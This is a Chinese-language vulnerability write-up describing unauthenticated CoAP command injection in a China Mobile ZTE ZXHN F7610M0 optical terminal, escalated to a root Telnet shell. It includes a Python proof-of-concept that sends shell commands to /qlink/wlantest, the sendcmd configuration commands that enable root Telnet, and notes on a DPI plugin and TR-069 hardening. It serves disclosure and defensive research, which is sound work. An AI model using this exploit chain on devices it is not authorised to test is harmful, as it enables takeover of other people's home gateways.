# 中兴 ZXHN F7610M0（中国移动）—— 未授权 CoAP 命令注入到 Root

> **语言 / Language**: [English](README.md) | [简体中文](README_CN.md)

**本文档仅为研究者在自己设备上进行的授权安全研究。**
本仓库不包含任何凭据、序列号、MAC 地址、公网 IP、用户数据或运营商账号信息，所有此类值均已替换为占位符。

> **法律与伦理声明**：本材料仅用于防御性安全研究和固件分析。请勿用于任何你不拥有、或未获得明确书面授权测试的设备。修改运营商管理的 CPE 可能违反服务协议并导致服务中断。作者对误用不承担任何责任。

---

## 摘要

一台中国移动定制的中兴 ZXHN F7610M0 XG-PON 光猫（固件 `V2.3.0P1T11`、`2.6.1-230712`，AArch64 架构）在 **UDP/5683 上暴露了未鉴权的 CoAP 服务**。其中 `/qlink/wlantest` 资源把一个 JSON 字段直接传入：

```
Runtime.exec(new String[]{"/bin/sh", "-c", <字段>})
```

利用链：

```
UDP/5683 CoAP POST /qlink/wlantest
  {"LinuxOrder": "<任意 shell 命令>"}
        |
        v
  OSGi 进程 (uid=osgi, gid=root) 执行 /bin/sh -c <LinuxOrder>
        |
        v
  通过 sendcmd 读写配置库 -> 开启 Telnet -> root shell
```

注入的命令以 `osgi` 用户（gid 为 `root`）身份运行，并非完整 root。完整 root 是通过设备**自身支持的配置机制**（`sendcmd`）拿到的——不需要内核漏洞。

---

## 目标设备

| 项目 | 值（已脱敏） |
|---|---|
| 厂商 / 型号 | 中兴 ZXHN F7610M0（中国移动定制） |
| 硬件 | ZX279131，ARM Cortex-A53，AArch64，512 MiB 内存 |
| 存储 | 256 MiB SPI NAND（UBI + JFFS2 分区） |
| 固件 | `V2.3.0P1Txx`（Bootloader `V2.3.0P1Nx`），构建标签 `230712` |
| 相关服务 | HTTP/HTTPS（80/443）、Java OSGi 网关（8080）、**CoAP（5683/udp）** |
| WAN 模式 | 上网走桥接（VLAN 已脱敏）；TR-069 走独立的路由 VLAN |

所有设备专属标识（SN、MAC、WAN VLAN ID、IP 地址）均已从本文移除。

---

## 第一部分 —— 漏洞是如何发现的

### 1.1 先做常规检查（以及为什么都失败了）

在找到真正的漏洞之前，先检查了常见的 CPE 攻击面：

- **Web 管理登录** —— 密码未知 / 已被运营商改掉；反复尝试触发了**登录延时锁定**（重要教训：不要爆破，几次失败就会把 Web 界面锁 10–30 分钟）。
- **厂商公开默认凭据**（如中国移动/电信的标准管理员默认值）—— Web 登录失败。
- **已知后门端点**（`telnetenable.cgi`、`web_shell_cmd.gch`、`usbbackup.cmd`、`system.cgi?telnet`）—— 在这个固件上全是 404 或空壳。
- **HTTP 上的 `zteOnu` 式"工厂模式"** —— 一开始误测在 8080 端口，那实际是运营商的 Java 服务，不是工厂接口。改到 80 端口后握手能走到认证，但返回 HTTP 401（`Your Auth is wrong, access is denied.`）。
- **已公开的中兴 HTTPD 栈溢出 CVE**（CVE-2024-45414/45415/45416）—— 影响的是其他产品线（H168/E500/Z500 路由器），且没有公开 PoC，不适用。

**经验**：在现代运营商 CPE 上，真正有价值的攻击面往往是自定义的 UDP/OSGi 服务，而不是 HTTP 管理后台。

### 1.2 固件获取与静态分析

从社区论坛获取了同型号的公开固件备份（版本更旧）。注意：中兴不公开发布光猫固件，社区 dump 是常见来源。内核镜像是 AES 加密的（与 U-Boot 的 `verify aes key` 吻合），但**根文件系统是明文 JFFS2**，可以完整解包。

用到的工具（本仓库 `scripts/` 里都有）：

| 工具 | 用途 |
|---|---|
| `fwscan.py` | 签名 / 熵 / 字符串扫描（替代 binwalk） |
| `jefferson` | JFFS2 解包（Windows 上需要打小补丁跳过 `mknod`/符号链接） |
| `ubireader` | UBI 卷解包 |
| `PySquashfsImage` | 从内嵌 `osgi.img` 解出 SquashFS |
| `classscan.py` | Java `.class` 常量池字符串提取 |
| `jawa` | 对单个可疑方法做 Java 字节码反汇编 |

分区表（某一份 dump）：

```
mtd2      U-Boot 环境变量（明文）
mtd7/8    内核（加密）
mtd9/10   osgi_ubifs（UBI）
mtd11     plugin_ubifs（UBI）—— OSGi bundles / 反诈 DPI 插件
mtd12     rootfs（JFFS2，明文）—— /bin/httpd、telnetd、tr069d 等
```

### 1.3 从静态分析到 UDP 攻击面

用 `classscan.py` 扫描所有解出的 OSGi JAR 后发现：

- 运营商的 "andlink" bundle 里有 `Runtime.exec("/bin/sh", "-c", ...)`。
- CoAP 资源类和 `/qlink/...` 端点名。
- 一个监听 **UDP/5683** 的服务 —— 之前的 TCP 端口扫描完全没扫到它。

通过未鉴权的 CoAP 请求拿到资源列表：

```
GET coap://<DEVICE>/.well-known/core
```

暴露出的资源包括：

```
</qlink>;rt="...", </qlink/ack>, </qlink/queryGwExt>, </qlink/request>,
</qlink/searchgw>, </qlink/regist>, </qlink/netinfo>, </qlink/wlantest>,
</gw/query/...>, </basic/regist>, ...
```

`/qlink/queryGwExt` 未鉴权就泄露了真实固件版本、序列号和 MAC（此处均已脱敏）。

---

## 第二部分 —— 漏洞本身

### 2.1 根因

实现 `/qlink/wlantest` 的类（在 `andlink` bundle 里）用 `jawa` 反汇编后确认：其 `handlePOST` 方法解析 JSON 请求，当存在特定键时，取某个字段放入传给 `Runtime.exec` 的命令数组：

```java
Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", <请求可控的字符串>});
```

没有任何白名单、转义或鉴权。

### 2.2 概念验证

```python
# scripts/coapcli.py —— 极简 CoAP 客户端，无第三方依赖
import os
os.environ["ONT_HOST"] = "<你自己的设备>"
from coapcli import request
import json

r = request("post", "qlink/wlantest",
            json.dumps({"LinuxOrder": "echo PWNED"}).encode())
print(r["payload"])   # -> PWNED
```

命令输出会随 CoAP 响应返回。超过约 512 字节的输出回传不可靠 —— 可先写入临时文件，再用 `dd bs=1 skip=... count=...` 分块读回。

用 `id` 确认执行身份：`uid=<osgi>, gid=0(root)`，即 Java OSGi 进程用户、root 组、无有效 capabilities。

### 2.3 本地提权到完整 root（利用设备自身机制）

固件内置的 shell（`sendcmd`）可以读写设备配置库。开启 Telnet 需要**两个**设置——漏掉第二个是常见坑：

```sh
# 1. 在配置库里启用 LAN Telnet
sendcmd 1 DB set TelnetCfg 0 Lan_Enable 1
sendcmd 1 DB set TelnetCfg 0 TSLan_UName root
sendcmd 1 DB set TelnetCfg 0 TSLan_UPwd '<自设密码>'
sendcmd 1 DB set TelnetCfg 0 Max_Con_Num 3
sendcmd 1 DB set TelnetCfg 0 InitSecLvl 3

# 2. 打开 23 端口的防火墙开关（关键！漏了这步端口不监听）
sendcmd 1 DB set PortControl 3 PortEnable 1

# 3. 持久化
sendcmd 1 DB save

# 4. 让 root 的监管进程 (pc) 用新配置重启 telnetd
sendcmd -pc kill <旧 telnetd 的 pid>
```

然后：

```
telnet <DEVICE> 23
login: root
password: <自设密码>
# id -> uid=0(root) gid=0(root)
```

注意：直接 kill `telnetd` 只会让监管进程用**旧**配置把它拉起来。要用 `sendcmd -pc kill <pid>`，让监管进程重新加载已保存的配置库。

---

## 第三部分 —— 攻陷后的发现（监控 / 隐私）

### 3.1 设备上跑了什么

进程清单包括（部分）：

- `init`、`pc`（进程监管）、`cspd`（配置/进程守护）
- `httpd`、`tr069d`、`upnpd`、`dnsmasq`、`smbd`/`nmbd`
- `osgid` → Java OSGi 框架（Felix + Jetty + Californium + andlink）
- `mqtt`、`svcabi`、`simulation`、`faultprocd`、`ossagentproc`
- `telnetd`

观察到的网络暴露：TCP 23/80/443/8080/139/445/58000（WAN 侧 TR-069 反向管理端口）和 UDP 53/67/5683。

### 3.2 反诈 DPI 插件

一个 OSGi bundle（`com.chinamobile.smartgateway.cmccdpi`）处于激活状态，并且**在抓取经过设备 CPU 的 HTTP 请求** —— 通过 45 秒内观察其配置文件从一条抓到的请求变成另一条（含完整 `RequestLine` 和 `User-Agent`）证实。

bundle 内含上报端点：

```
/rest/cmcc_softprobe/home_gateway/realtime
/rest/cmcc_softprobe/home_gateway/periodicmessage
/rest/cmcc_softprobe/home_gateway/bootmessage
/rest/cmcc_softprobe/home_gateway/alarm
/rest/cmcc_softprobe/home_gateway/checkaddress
```

以及一份运营商 DPI 服务器列表（域名/IP 此处省略）。

存储：只保留**最近一条**抓到的请求，存在可写的 `/usr/plugin` UBI 分区下的一个小配置文件里（每次被覆盖）—— 设备上没有发现长期的浏览历史日志。

### 3.3 桥接模式的细节

上网 WAN 连接配置为**桥接**（802.1Q VLAN，`ConnType=4`），PPPoE 在下游路由器上终结，而不是光猫。硬件桥接的流量不经过光猫 CPU，因此这个 DPI 看不到。DPI 只能抓到经过光猫自身路由协议栈的流量（例如独立的管理 LAN）。确切边界是从桥接拓扑和抓到请求的源地址**推断**出来的 —— **没有**用路由器后面的设备做实验证实。

### 3.4 TR-069

TR-069 处于开启状态，周期上报间隔约 20 小时，ACS URL 为运营商地址（已脱敏）。WAN 侧 TCP/58000 监听是 TR-069 的连接请求端点。

---

## 第四部分 —— 已实施的加固（防御性记录）

以下是在研究者自己设备上采取的步骤，记录出来是为了让防御者理解持久化机制，并非通用配方。

1. **废掉 TR-069** —— 设置 `Tr069Enable=0`、`PeriodicInformEnable=0`，ACS URL 指向 localhost 黑洞，清空 `ConnectionRequestURL`，禁用 TR-069 WAN 连接，然后 `DB save`。
   - 注意：`tr069d` 进程会被 `cspd` 无条件拉起，单纯 kill 无效。它的二进制在只读 JFFS2 rootfs 上。这台设备把 rootfs 重新挂载为可写，把二进制改名为 `tr069d.disabled`（并保留备份），之后进程再没回来。**这是侵入性操作，可能违反服务协议。**
2. **停掉 DPI 插件** —— 删除可写 `bdl/` 目录里的 `cmccdpi.jar` 符号链接，删掉它的 OSGi 缓存目录，重启 `osgid` 让 JVM 重新加载 bundle。监管进程在重启时重新生成了符号链接，但由于缓存已删、配置目录锁为只读，插件没有恢复抓流量（50 秒观察文件无变化证实）。
3. **锁定监控目录** —— 对 DPI 配置目录和 `bdl/` 执行 `chmod 555`，对其配置文件和 blacklist 执行 `chmod 444`，让 OSGi 进程无法写回。
4. **修改 Telnet root 密码** —— 通过配置库修改，并让监管进程重启 `telnetd`。

脱敏后的验证快照在 `evidence/`。

---

## 第五部分 —— 仓库文件

```
README.md                    本文档（英文）
README_CN.md                 本文档（中文）
scripts/coapcli.py            极简 CoAP 客户端（GET/POST）
scripts/telnet_cmd.py         攻陷后侦察用的 telnet 命令执行器
scripts/fwscan.py             固件签名 / 熵 / 字符串扫描器
scripts/classscan.py          Java class 常量池扫描器
evidence/                     脱敏后的命令输出快照
firmware/                     社区固件 dump + 预解包 rootfs
                              （Git LFS；见 firmware/README.md / README_CN.md —— 仅供只读分析，切勿刷机）
```

`fwscan.py` 和 `classscan.py` 是通用分析工具，对任何你有权分析的固件镜像运行都是安全的。

## 第六部分 —— 防御启示

- 不要在 LAN 上无鉴权暴露 CoAP/OSGi 管理服务。
- 永远不要用拼接不可信 JSON 字段的方式构造 shell 命令；应使用参数数组和严格白名单。
- 网关插件应以最小权限运行；避免 Java 进程以 `gid=root` 运行。
- TR-069 应限制在严格必需的范围内，并监控非预期的 ACS 活动。
- 如果发现类似问题，请通过协调披露渠道向厂商/运营商报告。
